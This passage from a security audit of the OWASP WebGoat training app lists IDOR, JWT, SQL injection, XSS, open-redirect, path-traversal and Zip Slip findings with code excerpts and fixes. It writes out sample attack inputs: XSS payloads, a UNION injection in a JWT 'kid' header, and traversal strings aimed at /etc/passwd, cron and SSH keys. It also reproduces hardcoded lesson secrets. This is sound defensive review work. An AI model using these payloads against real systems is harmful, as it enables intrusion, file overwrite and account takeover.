- **Explanation**: The endpoint takes the target `userId` directly from the URL path and never verifies that it matches the authenticated user's ID (`authUserId` is read but only used to detect when the victim submits *their own* ID, which is rejected). Any authenticated user can issue `PUT /IDOR/profile/{victimUserId}` with an arbitrary JSON body and modify another user's profile, including the `role` field. Because the handler explicitly honors a client-supplied low role value (`role <= 1`) combined with `color == "red"` as the "success" condition, an attacker can escalate the victim's (or their own re-submitted) role to a privileged one — a horizontal privilege escalation that also enables vertical privilege escalation via role manipulation. Impact: unauthorized modification of other users' data and privilege escalation. (Note: this is an intentionally vulnerable lesson in WebGoat, but the flaw is real and exploitable as written; in production code the fix is to derive the target identity server-side and enforce an ownership/authorization check before applying the update.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing horizontal access control on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49-55`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The `userId` path variable is fully attacker-controlled and is used to construct a `UserProfile` without any server-side verification that the authenticated user (`idor-authenticated-user-id` from the session) is authorized to view the requested profile. Any authenticated user can enumerate or request arbitrary user IDs (e.g., `/IDOR/profile/2342388`) and retrieve another user's profile data, which is returned in the response output. The comment in the code itself acknowledges the missing horizontal access control check. Impact: unauthorized disclosure of other users' profile information (broken access control / IDOR).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing key in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user password and the HS512 signing key are hardcoded constants. Anyone with access to the source, the compiled artifact, or a decompiled build can authenticate as `Jerry` (line 61) and, more importantly, forge arbitrary JWTs signed with `JWT_PASSWORD` (lines 73, 91, 121). A forged token with `user=Tom` (and any `alg` the parser accepts) passes verification in `checkout` (line 91-98), yielding a full authentication bypass for any user.

### [HIGH] Expired JWT accepted and used to mint new tokens; refresh token not bound to the user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-133`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}

if (user == null || refreshToken == null) {
  return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The `newToken` endpoint explicitly catches `ExpiredJwtException` and extracts the `user` claim from the expired token instead of rejecting it. The refresh token is not validated against the user it was issued to — any valid refresh token (e.g., one the attacker legitimately obtained for their own account) can be redeemed with a victim's expired access token. An attacker who captures any of Tom's previously issued (now expired) tokens and holds one of their own refresh tokens receives fresh, validly-signed access tokens for `user=Tom`, gaining Tom's privileges on `/JWT/refresh/checkout`.

### [MEDIUM] Access tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```java
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: No `setExpiration` is set on the access token, so issued JWTs are valid indefinitely. A leaked access token (for Jerry or, via the forging issue above, Tom) remains usable forever with no server-side revocation mechanism, defeating the purpose of the refresh-token rotation design.

### [MEDIUM] Refresh tokens generated with non-cryptographic randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```java
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` is backed by `java.util.Random`, which is not cryptographically secure and uses a predictable 48-bit seed. Refresh tokens are bearer credentials that grant new access tokens; an attacker who can infer the RNG state (e.g., by observing tokens issued from the same JVM) can predict other users' refresh tokens and redeem them for access tokens under the victim's identity. `SecureRandom` should be used instead.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, hardcoded JWT signing secret chosen with a predictable PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 key used to sign all JWTs issued by `/JWT/secret/gettoken` is one of only five hardcoded dictionary words, selected with `java.util.Random` (a non-cryptographic PRNG whose seed is predictable). An attacker can brute-force the token signature against these five candidate secrets offline (a single word, Base64-encoded, as an HS256 key), forge arbitrary JWTs — including any `username` or `Role` claim — and have them accepted by the `login` endpoint at line 63 (`Jwts.parser().setSigningKey(JWT_SECRET)`), fully bypassing token-based authentication/authorization. Even ignoring the dictionary, `new Random()` without a seed is derived from a guessable value, so the "secret" provides no real entropy. A cryptographically random, per-deployment secret of sufficient length (e.g., generated with `SecureRandom` and stored outside the source) is required.

### [LOW] Verbatim exception message reflected back to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is returned in the HTTP response for any attacker-supplied `token`. Parser error messages (e.g., from jjwt) can disclose internal details such as the expected signature algorithm, header structure, or key handling behavior, which directly assists an offline brute-force of the weak signing secret above and aids crafting forged tokens. Error handling should return a generic message and log details server-side.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded, low-entropy JWT signing secret enables token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key used for all JWTs is a hardcoded constant derived from the dictionary word `"victory"` (merely Base64-encoded, which provides no cryptographic protection). Anyone with access to the source, the JAR, or a short offline brute-force/dictionary attack against a captured token recovers the key. With the key, an attacker can mint arbitrary tokens — including one with `admin=true` or any `user` value — fully bypassing authentication and authorization in this endpoint (see `getVotes`, `vote`, `resetVotes`).

### [HIGH] Authorization decision based solely on attacker-controllable JWT claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```java
Claims claims = (Claims) jwt.getBody();
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) {
  return failed(this).feedback("jwt-only-admin").build();
} else {
  votes.values().forEach(vote -> vote.reset());
```
- **Explanation**: The privileged "reset votes" action grants admin rights purely based on the `admin` claim inside the client-supplied JWT, with no server-side session or role lookup. Since the token is signed with a hardcoded, guessable key (line 56), an attacker can self-issue a token with `admin=true` and invoke `POST /JWT/votings` to reset all vote data. Even without key recovery, the design of deriving authorization from an unverified-against-backend claim is a broken access control pattern.

### [MEDIUM] Authentication check uses substring match, allowing login as unintended principals
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-647 (Use of Non-Canonical URL Parse Result...) — more precisely CWE-285/CWE-863: incorrect authorization check; best classified as **CWE-697 (Incorrect Comparison)** leading to auth bypass
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"` and the check is a substring `contains`, not an equality check against a set of users. Any substring — e.g. `user=Jerry`, `user=mJ`, or even an empty string (`"".contains("")` is true) — passes authentication and yields a signed token for a user that was never registered. An attacker can therefore obtain a valid `access_token` for arbitrary "users" without knowing valid credentials, gaining the `UserView` serialization and voting rights in `vote()` (which performs the same flawed check at line 180).

### [MEDIUM] Session cookie missing HttpOnly and Secure attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie (a bearer credential granting voting and, when forged, admin actions) is set without `HttpOnly` or `Secure`. Any XSS on the site can exfiltrate the token via `document.cookie`, and the token can be sent over plaintext HTTP, enabling session hijacking. The same issue applies to the empty cookie set on the failure path (lines 125–126).

### [LOW] JWTs never expire and carry a future-dated `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The issued token contains no `exp` claim, so it remains valid forever once stolen; the parser (`Jwts.parser().setSigningKey(...).parse(...)`) does not enforce any expiration. Additionally, `iat` is set 10 days in the future, corrupting any timestamp-based validation. A stolen or forged token can be replayed indefinitely.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-controlled JWT header (the `token` request parameter) and is concatenated into a SQL query without any parameterization or validation. An attacker submits a token whose header contains e.g. `kid: "x' UNION SELECT 'c2VjcmV0' --"` (Base64 of a key they know) so the query returns the attacker-chosen key. The parser then verifies the token's signature with that attacker-supplied key, so the attacker can forge a validly-signed JWT with `"username": "Tom"` and pass the check at line 95, deleting votes as an unauthorized user. Depending on the underlying database, the injection can also be escalated to stacked queries or time-based data exfiltration from the `jwt_keys` and other tables.

### [LOW] SQL exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:81,88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
...
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException` message is echoed back in the HTTP response. Error messages from the JDBC driver frequently include the failing SQL statement, table/column names, and database-specific syntax details, which helps an attacker refine the SQL injection in the `kid` lookup (e.g., confirming the UNION-based key injection succeeded or enumerating schema via error-based techniques).

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The admin password is generated at startup and then written, Base64-encoded, to the application log at INFO level. Base64 is trivially reversible encoding, not protection, so the effective admin credential is stored in plaintext in log files. Any attacker or low-privileged user who can read the logs (log aggregation systems, shared log directories, support staff, log-bleeding/log-injection into viewing consoles) obtains the "Admin" password and can pass the check at line 43 (`password.equals(this.password)`), gaining admin-level access to the functionality protected by this endpoint. Credentials should never be logged; if logging is required for the exercise, the secret should be retrievable only through an intended, access-controlled channel.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via unsanitized `username` echoed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The user-controlled `username` parameter is transformed into HTML (`\n` → `<br/>`) and reflected verbatim in the `AttackResult.output`, which is rendered in the browser. The only filtering is a blocklist check for the literal strings `<p>` and `<div>` (line 28), which is trivially bypassed with any other HTML/JS payload such as `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, or `<svg onload=...>`. An attacker can craft a link to `/LogSpoofing/log-spoofing?username=<img src=x onerror=...>&password=x` that executes arbitrary JavaScript in the victim's session context (cookie theft, session hijacking, defacement of the response). The blocklist approach is ineffective; output must be HTML-encoded before being placed into the response.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Weak password hashing: fast digest with static, predictable salt and no key stretching
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: Passwords are hashed with a single unsalted-per-user SHA-256 invocation. The salt is a static, short, application-wide value (`passwordSalt`), and the username is appended in a fully predictable format, so once the salt is known (it is embedded in every generated hash's input structure and can be recovered from any leaked hash + its known plaintext, or from the source/config), an attacker can precompute rainbow tables or run high-speed GPU dictionary/brute-force attacks against all users simultaneously. A single SHA-256 round offers no work-factor defense: billions of guesses per second are feasible, so weak passwords are cracked almost instantly. If a database dump or these `DisplayUser` objects (which carry `userHash` via the Lombok `@Getter` and are explicitly meant to be rendered for admin viewing) leak, all user credentials are effectively exposed. Passwords must be hashed with a memory/CPU-hard, salted KDF such as Argon2id, bcrypt, or PBKDF2 with a high iteration count and a unique random per-user salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded predictable password salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts are fixed, hardcoded string constants shared across all users. Because the salt is identical for every account and is baked into the source (and thus recoverable from the compiled artifact or version control), an attacker who obtains the password hashes can attack all accounts simultaneously with precomputed/rainbow tables or offline brute-force, and identical passwords produce identical hashes enabling cross-account comparison. Salts must be unique per user and stored alongside the hash (e.g., via BCrypt/Argon2 which handle salting internally). Note: in this specific project (OWASP WebGoat) the constants are intentionally insecure as part of a training lesson, but in any real application this pattern is a genuine weakness.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization check on user creation endpoint (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-88`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
```
- **Explanation**: The `addUser` endpoint accepts an attacker-controlled `User` object from the request body and persists it directly via `userRepository.save(newUser)` without any authentication/authorization check (unlike `usersFixed`, which at least verifies the caller is an admin). Any user — or unauthenticated attacker if the route is not otherwise protected — can POST a crafted JSON body to `/access-control/users` (or `/access-control/users-admin-fix`) and create arbitrary accounts, including accounts with elevated/admin attributes if the `User` model exposes such fields (mass binding of the full entity from the request body). This allows privilege escalation and persistence of rogue accounts in the application.

### [MEDIUM] User enumeration / sensitive data exposure via unauthenticated user-list service
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-200
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: The JSON service endpoint returns all users in the system with no ownership or role check — any authenticated (or possibly anonymous) user can retrieve the complete user list. `DisplayUser` is constructed with `PASSWORD_SALT_SIMPLE`, meaning password-derived material (hash/salt) is included in the response, enabling offline password cracking and account enumeration. Contrast with `usersFixed`, which correctly restricts access to admins, showing the intended control was omitted here.

### [LOW] Hardcoded password salt used for user data rendering
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43` (and `:57`, `:70`)
- **CWE**: CWE-798
- **Evidence**:
```java
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: The salt values `PASSWORD_SALT_SIMPLE` and `PASSWORD_SALT_ADMIN` are compile-time constants imported from `MissingFunctionAC`. Hardcoded cryptographic salts are effectively public (they ship in the artifact and are exposed via the API responses above), defeating the purpose of salting and making offline cracking of any exposed password hashes straightforward. Salts should be random per-user and never double as a "secret" differentiating admin vs. simple views.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation of the target (no allowlist of trusted hosts, no scheme check, no protocol-relative URL filtering). An attacker can craft a link such as `https://<victim-webgoat-host>/OpenRedirect/realRedirect?url=https://evil.example.com/phish` or `url=//evil.example.com`, and the server responds with a `302` redirect to the attacker-controlled site. Because the redirect originates from the trusted application domain, this can be abused for phishing, luring victims to malware, or stealing OAuth/SSO authorization codes and tokens that are delivered via redirect URIs. Impact includes credential/phishing attacks and possible chaining into SSRF-adjacent flows if the URL is later fetched server-side.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via user-controlled `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-43`
- **CWE**: CWE-22
- **Evidence**:
```java
    @PostMapping(
        value = "/PathTraversal/profile-upload",
        consumes = ALL_VALUE,
        produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFile") MultipartFile file,
        @RequestParam(value = "fullName", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName, username);
    }
```
- **Explanation**: The `fullName` request parameter is raw, attacker-controlled input that is passed unsanitized into `ProfileUploadBase.execute()`, where it is used to construct the destination path for the uploaded file (this is also confirmed by the assignment hints `path-traversal-profile.hint1-3`, which point at a path-traversal lesson). An attacker can supply a value such as `../../../../../etc/passwd` or, on Windows, `..\..\evil.jsp`, causing the uploaded file to be written outside the intended profile directory (CWE-22). Depending on the deployment, this allows overwriting arbitrary files writable by the application user — e.g., overwriting configuration files, cron scripts, or dropping a web shell if the target directory is web-served — leading to remote code execution or full server compromise. No canonicalization, whitelist validation, or `resolve`-and-`startsWith` containment check is applied to `fullName` anywhere in this controller before it reaches the file-writing sink.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` comes straight from user input and is concatenated into a `File` path without any sanitization or canonical-path check before writing. An attacker can supply a name such as `../../../../etc/passwd` or `../../../webapps/app/shell.jsp` to create/overwrite files outside the intended upload directory with attacker-controlled content (the uploaded file bytes). Overwriting configuration files, cron jobs, or application artifacts can lead to remote code execution or full system compromise. The traversal detection in `attemptWasMade()`/`solvedIt()` only runs *after* the file has already been written, so it detects the attack but does not prevent it.

### [HIGH] Path traversal and arbitrary directory deletion via username
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is unsanitized and directly concatenated into the directory path. A username such as `../../..` resolves the "upload directory" to an arbitrary location on the filesystem. Since any existing directory at that path is first **deleted recursively** (`FileSystemUtils.deleteRecursively`) and then recreated, an attacker can wipe arbitrary directories writable by the application user (e.g., the entire WebGoat home, other users' data, or application directories), causing denial of service and data loss, and can also create directories at arbitrary locations.

### [MEDIUM] Arbitrary file read via username traversal in profile picture retrieval
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103-113`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
...
try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
  return Base64.getEncoder().encode(FileCopyUtils.copyToByteArray(inputStream));
}
```
- **Explanation**: The `username` used to locate the profile picture directory is not validated, so a traversal sequence such as `../../..` points the directory listing at any location on the filesystem. The contents of a file in that directory are then read and returned base64-encoded in the HTTP response. Note also that line 112 reads `profileDirectoryFiles[0]` rather than the extension-filtered `file` from the stream, so even files whose extension is *not* `jpg`/`png` (e.g., `application.properties`, private keys) can be exfiltrated, enabling sensitive file disclosure.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization bypassable via "....//" pattern
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-23
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single, non-recursive `String.replace("../", "")`. This sanitization is trivially bypassable:
  - An input such as `....//....//etc//passwd` becomes `..//..//etc//passwd` after one pass of `replace`, because removing the non-overlapping `../` occurrences re-forms new `../` sequences from the remaining characters. A single-pass replace does not re-scan its own output, so traversal sequences survive.
  - On Windows deployments, `..\` sequences are not filtered at all.
  - An absolute path (e.g., a filename starting with `/` or `C:\`) is also not neutralized and typically resolves outside the intended upload directory when joined with the base path.

  An attacker who controls `fullNameFix` can therefore cause the file write (in `execute`) and the file read (in `getProfilePicture`) to target arbitrary locations on the server filesystem, enabling arbitrary file write (e.g., overwriting configuration or planting executable content) and arbitrary file read (e.g., retrieving password files, private keys, or application secrets), depending on what `ProfileUploadBase` does with the resolved path. A robust fix would normalize the resolved path (e.g., `Path.normalize()`) and verify it remains within the intended base directory, rather than filtering raw input strings.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in picture retrieval bypassed via URL-encoding (arbitrary file read)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-107`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

  if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
    return ResponseEntity.ok()
        .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
        .body(FileCopyUtils.copyToByteArray(catPicture));
  }
```
- **Explanation**: The blacklist check is performed on the *raw* query string (`request.getQueryString()`), which still contains URL-encoded characters, while the `id` parameter used to build the file path is *decoded* by `request.getParameter()`. An attacker supplies `id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg`: the raw query string contains neither `..` nor `/`, so the guard passes, but after decoding `id` becomes `../../path-traversal-secret.jpg` and `new File(catPicturesDirectory, id + ".jpg")` resolves outside the intended directory. Because the filename contains `path-traversal-secret.jpg`, the file's contents are returned verbatim to the attacker. On Windows, a backslash (`%5c`) bypasses the `/` check as well. This is a blacklisting approach instead of canonicalization + containment validation, and it leaks files stored outside the web-root (here, the secret file two directory levels above the picture directory).

### [MEDIUM] Directory listing / file existence oracle outside intended directory via traversal
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the resolved file does not exist, the endpoint returns `listFiles()` of the file's *parent directory*. Since `id` is attacker-controlled and only weakly filtered (see the encoding bypass above), a request such as `id=%2e%2e%2f%2e%2e` (decoded to `../..`) makes `catPicture.getParentFile()` point to an ancestor directory outside `catPicturesDirectory`, and its full file listing is echoed back in the response body. This discloses server filesystem structure and file names in arbitrary ancestor directories, aiding further attacks. Additionally, `listFiles()` returns `null` for non-existent/non-directory paths, causing a `NullPointerException` (DoS on that request path).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-23 (Path Traversal) / CWE-409 (Improper Handling of Highly Compressed Data / Zip Bomb context — here specifically Zip Slip)
- **Evidence**:
```
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name (`e.getName()`) is attacker-controlled and is used directly to build the destination path without any canonicalization or validation that the resolved path stays inside `tmpZipDirectory`. `new File(parent, "../../../../../etc/cron.d/evil")` resolves outside the temp directory, and `Files.copy(..., REPLACE_EXISTING)` then writes arbitrary attacker-controlled content to any location writable by the WebGoat process (e.g., overwriting `~/.ssh/authorized_keys`, startup scripts, or application JARs), leading to arbitrary file overwrite and potentially remote code execution. The fix is to validate `f.toPath().normalize().startsWith(tmpZipDirectory)` before extraction.

### [MEDIUM] Path traversal via attacker-controlled upload filename when saving the ZIP
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-23 (Path Traversal)
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is fully client-controlled (it comes from the multipart request headers). A filename such as `../../../../tmp/evil.zip` causes `Path.resolve()` to escape the temp directory, so the uploaded file contents are written to an arbitrary path on the server (with `REPLACE_EXISTING`-like overwrite semantics of `FileCopyUtils.copy`). This enables arbitrary file creation/overwrite outside the intended directory. The filename should be sanitized to a bare name (e.g., `Paths.get(filename).getFileName()`) or replaced with a server-generated random name.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable session cookie (no integrity protection)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-102`
- **CWE**: CWE-347
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      ...
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
